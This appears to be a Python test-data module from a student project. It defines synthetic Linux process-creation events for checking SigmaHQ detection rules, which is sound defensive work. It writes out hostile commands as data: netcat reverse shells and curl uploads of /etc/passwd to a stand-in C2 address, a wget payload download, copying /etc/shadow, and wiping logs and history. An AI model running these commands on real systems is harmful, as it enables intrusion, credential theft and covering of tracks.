"""
Event set L1: Linux process creation events for gate checks (FYP-II, 2026-12-13).

Why: the proposal scope for synthetic validation is "Windows Event Log and Syslog".
Every set so far is Windows. On Linux, Sysmon for Linux writes its events to syslog
(Event ID 1, process creation, with the same field names as on Windows), and SigmaHQ
rules for them use logsource product: linux, category: process_creation. This set is
built like event set E1 (generator/techniques_events.py):

  - every technique has a SigmaHQ reference rule (commit 97a340da, the same commit as
    Set 4 and E1, downloaded by tools/download_linux_rules.py into
    data/sigmahq_rules_linux/) that must PASS: fire on shown and variant, stay quiet
    on the near-miss and the extras
  - the variant is the same behaviour written another way (another tool, flag or file)
  - evasions: forms a careful rule still catches (another install path of the tool,
    another target); used for the 'robust' flag
  - events are plain text, no real malware; IPs are from the documentation ranges

Only process creation is covered. Other syslog sources (auth.log, sshd, sudo) have
no field structure in Sigma (keyword rules) and are not in this set.

ids: the classic ATT&CK id is used (same as the other sets). The SigmaHQ rule's own
tag, which may use a newer id, is kept in 'sigma_tag'.
"""
FIELDS = ["Image", "CommandLine", "ParentImage", "ParentCommandLine", "User", "CurrentDirectory"]
BASE = {"Image": "", "CommandLine": "", "ParentImage": "/usr/bin/bash", "ParentCommandLine": "-bash",
        "User": "student", "CurrentDirectory": "/home/student"}
C2 = "203.0.113.7"


def P(image, cmd, **kw):
    e = {"Image": image, "CommandLine": cmd}
    e.update(kw)
    return e


EVENTS = {
    "T1070.002": {
        "name": "Clear Linux or Mac System Logs", "sigma_tag": "attack.t1685.006",
        "reference": "proc_creation_lnx_clear_syslog.yml",
        "description": "A user empties or removes the system log file /var/log/syslog.",
        "shown": P("/usr/bin/rm", "rm -f /var/log/syslog"),
        "variant": P("/usr/bin/truncate", "truncate -s 0 /var/log/syslog"),
        "benign": P("/usr/bin/tail", "tail -n 50 /var/log/messages"),
        "extra_benign": [P("/usr/bin/rm", "rm -f /home/student/build.log"),
                         P("/usr/sbin/logrotate", "logrotate /etc/logrotate.conf")],
        "evasions": {"bin_path": P("/bin/rm", "rm -rf /var/log/syslog"),
                     "unlink": P("/usr/bin/unlink", "unlink /var/log/syslog")},
    },
    "T1105": {
        "name": "Ingress Tool Transfer", "sigma_tag": "attack.t1105",
        "reference": "proc_creation_lnx_wget_download_suspicious_directory.yml",
        "description": "wget saves a file from a remote server into /tmp.",
        "shown": P("/usr/bin/wget", f"wget http://{C2}/k.sh -O /tmp/k.sh"),
        "variant": P("/usr/bin/wget", f"wget --output-document=/tmp/.cache/upd http://{C2}:8080/upd"),
        "benign": P("/usr/bin/wget", "wget -O /home/student/ubuntu.iso https://releases.ubuntu.com/24.04/ubuntu.iso"),
        "extra_benign": [P("/usr/bin/wget", "wget -q https://example.org/docs/tmp/readme.txt"),
                         P("/usr/bin/curl", f"curl -o /tmp/k.sh http://{C2}/k.sh")],
        "evasions": {"bin_path": P("/bin/wget", f"wget -O /tmp/x http://{C2}/x")},
    },
    "T1059.006": {
        "name": "Python", "sigma_tag": "attack.t1059",
        "reference": "proc_creation_lnx_python_pty_spawn.yml",
        "description": "Python is used to spawn an interactive terminal (a common step after a reverse shell).",
        "shown": P("/usr/bin/python3", "python3 -c 'import pty;pty.spawn(\"/bin/bash\")'"),
        "variant": P("/usr/bin/python2.7", "python2.7 -c 'from pty import spawn; spawn(\"/bin/sh\")'"),
        "benign": P("/usr/bin/python3", "python3 -c 'import os; print(os.getcwd())'"),
        "extra_benign": [P("/usr/bin/python3", "python3 -m venv /home/student/env"),
                         P("/usr/bin/python3", "python3 /home/student/spawn_workers.py")],
        "evasions": {"versioned": P("/usr/bin/python3.11", "python3.11 -c 'import pty; pty.spawn(\"/bin/zsh\")'")},
    },
    "T1003.008": {
        "name": "/etc/passwd and /etc/shadow", "sigma_tag": "attack.t1552.001",
        "reference": "proc_creation_lnx_cp_passwd_or_shadow_tmp.yml",
        "description": "The shadow or passwd file is copied into /tmp to be read or sent out later.",
        "shown": P("/usr/bin/cp", "cp /etc/shadow /tmp/s.txt", User="root"),
        "variant": P("/usr/bin/cp", "cp /etc/passwd /tmp/.p.bak", User="root"),
        "benign": P("/usr/bin/cp", "cp /etc/hosts /tmp/hosts.bak"),
        "extra_benign": [P("/usr/bin/cp", "cp /etc/shadow /root/shadow.bak", User="root"),
                         P("/usr/bin/cat", "cat /etc/passwd")],
        "evasions": {"bin_path": P("/bin/cp", "cp /etc/shadow /tmp/x", User="root")},
    },
    "T1562.004": {
        "name": "Disable or Modify System Firewall", "sigma_tag": "attack.t1686",
        "reference": "proc_creation_lnx_disable_ufw.yml",
        "description": "The Uncomplicated Firewall (ufw) is turned off.",
        "shown": P("/usr/sbin/ufw", "ufw disable", User="root"),
        # Not "systemctl disable ufw": the reference rule needs 'ufw ' with a space after it,
        # so it misses that command when ufw ends the line (found 2026-12-13), although the
        # rule's own comment says it covers it.
        "variant": P("/usr/sbin/ufw", "ufw --force disable", User="root"),
        "benign": P("/usr/sbin/ufw", "ufw status verbose", User="root"),
        "extra_benign": [P("/usr/sbin/ufw", "ufw allow 22/tcp", User="root"),
                         P("/usr/bin/systemctl", "systemctl enable ufw", User="root")],
        "evasions": {"init_script": P("/usr/lib/ufw/ufw-init", "/usr/lib/ufw/ufw-init force-stop", User="root")},
    },
    "T1070.003": {
        "name": "Clear Command History", "sigma_tag": "attack.t1565.001",
        "reference": "proc_creation_lnx_susp_history_delete.yml",
        "description": "The shell history file is deleted.",
        "shown": P("/usr/bin/rm", "rm /home/student/.bash_history"),
        "variant": P("/usr/bin/shred", "shred -u /root/.zsh_history", User="root"),
        "benign": P("/usr/bin/rm", "rm /home/student/.bashrc.bak"),
        "extra_benign": [P("/usr/bin/cat", "cat /home/student/.bash_history"),
                         P("/usr/bin/rm", "rm -r /home/student/history_project")],
        "evasions": {"unlink": P("/usr/bin/unlink", "unlink /home/student/.python_history")},
    },
    "T1053.003": {
        "name": "Cron", "sigma_tag": "attack.t1053.003",
        "reference": "proc_creation_lnx_schedule_task_job_cron.yml",
        "description": "A crontab is installed from a file in /tmp.",
        "shown": P("/usr/bin/crontab", "crontab /tmp/.c"),
        "variant": P("/usr/bin/crontab", "crontab -u www-data /tmp/jobs.txt", User="root"),
        "benign": P("/usr/bin/crontab", "crontab -l"),
        "extra_benign": [P("/usr/bin/crontab", "crontab /home/student/my.cron"),
                         P("/usr/bin/cat", "cat /tmp/jobs.txt")],
        "evasions": {"bin_path": P("/bin/crontab", "crontab /tmp/x")},
    },
    "T1548.001": {
        "name": "Setuid and Setgid", "sigma_tag": "attack.t1548.001",
        "reference": "proc_creation_lnx_setgid_setuid.yml",
        "description": "A shell one-liner makes a file owned by root and sets the setuid bit on it.",
        "shown": P("/usr/bin/sh", "sh -c 'chown root:root /tmp/.r && chmod u+s /tmp/.r'", User="root"),
        "variant": P("/usr/bin/bash", "bash -c 'chown root /var/tmp/b; chmod g+s /var/tmp/b'", User="root"),
        "benign": P("/usr/bin/sh", "sh -c 'chown root /opt/app/run && chmod 755 /opt/app/run'", User="root"),
        "extra_benign": [P("/usr/bin/chmod", "chmod u+x /home/student/script.sh"),
                         P("/usr/bin/sh", "sh -c 'chown student /home/student/f && chmod u+s /home/student/f'")],
        "evasions": {"dash": P("/usr/bin/dash", "dash -c 'chown root /tmp/d && chmod u+s /tmp/d'", User="root")},
    },
    "T1562.012": {
        "name": "Disable or Modify Linux Audit System", "sigma_tag": "attack.t1685.004",
        "reference": "proc_creation_lnx_auditctl_clear_rules.yml",
        "description": "All audit rules are deleted with auditctl.",
        "shown": P("/usr/sbin/auditctl", "auditctl -D", User="root"),
        "variant": P("/sbin/auditctl", "/sbin/auditctl -D -k ''", User="root"),
        "benign": P("/usr/sbin/auditctl", "auditctl -l", User="root"),
        "extra_benign": [P("/usr/sbin/auditctl", "auditctl -s", User="root"),
                         P("/usr/sbin/auditctl", "auditctl -w /etc/passwd -p wa -k passwd", User="root")],
        "evasions": {},
    },
    "T1222.002": {
        "name": "Linux and Mac File and Directory Permissions Modification", "sigma_tag": "attack.t1222.002",
        "reference": "proc_creation_lnx_chattr_immutable_removal.yml",
        "description": "The immutable flag is removed from a file so it can be changed.",
        "shown": P("/usr/bin/chattr", "chattr -i /etc/ld.so.preload", User="root"),
        "variant": P("/usr/bin/chattr", "chattr -i -a /root/.ssh/authorized_keys", User="root"),
        "benign": P("/usr/bin/chattr", "chattr +i /etc/resolv.conf", User="root"),
        "extra_benign": [P("/usr/bin/lsattr", "lsattr /etc/ld.so.preload", User="root")],
        "evasions": {"bin_path": P("/bin/chattr", "chattr -i /etc/crontab", User="root")},
    },
    "T1059.004": {
        "name": "Unix Shell", "sigma_tag": "attack.t1059",
        "reference": "proc_creation_lnx_netcat_reverse_shell.yml",
        "description": "netcat runs a shell for a remote host (reverse shell).",
        "shown": P("/usr/bin/nc.traditional", f"nc -e /bin/bash {C2} 4444"),
        "variant": P("/usr/bin/ncat", f"ncat {C2} 443 -e /bin/sh"),
        "benign": P("/usr/bin/nc.traditional", "nc -zv 10.0.0.5 22"),
        "extra_benign": [P("/usr/bin/nc.openbsd", "nc -l 8080"),
                         P("/usr/bin/bash", "bash /home/student/backup.sh")],
        "evasions": {"netcat_name": P("/usr/bin/netcat", f"netcat -c sh {C2} 53")},
    },
    "T1567": {
        "name": "Exfiltration Over Web Service", "sigma_tag": "attack.t1567",
        "reference": "proc_creation_lnx_susp_curl_fileupload.yml",
        "description": "curl uploads a local file to a remote web server.",
        "shown": P("/usr/bin/curl", f"curl -F 'f=@/tmp/s.txt' http://{C2}/up"),
        "variant": P("/usr/bin/curl", "curl --upload-file /tmp/a.tgz https://transfer.example.net/a.tgz"),
        "benign": P("/usr/bin/curl", "curl -s https://api.example.com/status"),
        "extra_benign": [P("/usr/bin/curl", "curl -d 'x=1' http://localhost:8080/api"),
                         P("/usr/bin/curl", "curl -o /tmp/f.tgz https://example.org/f.tgz")],
        "evasions": {"data_binary": P("/usr/bin/curl", f"curl --data-binary @/etc/passwd http://{C2}/p")},
    },
}


def event(data):
    e = dict(BASE)
    e.update(data)
    return e


def items():
    """(technique, entry) for every technique in the set."""
    yield from EVENTS.items()
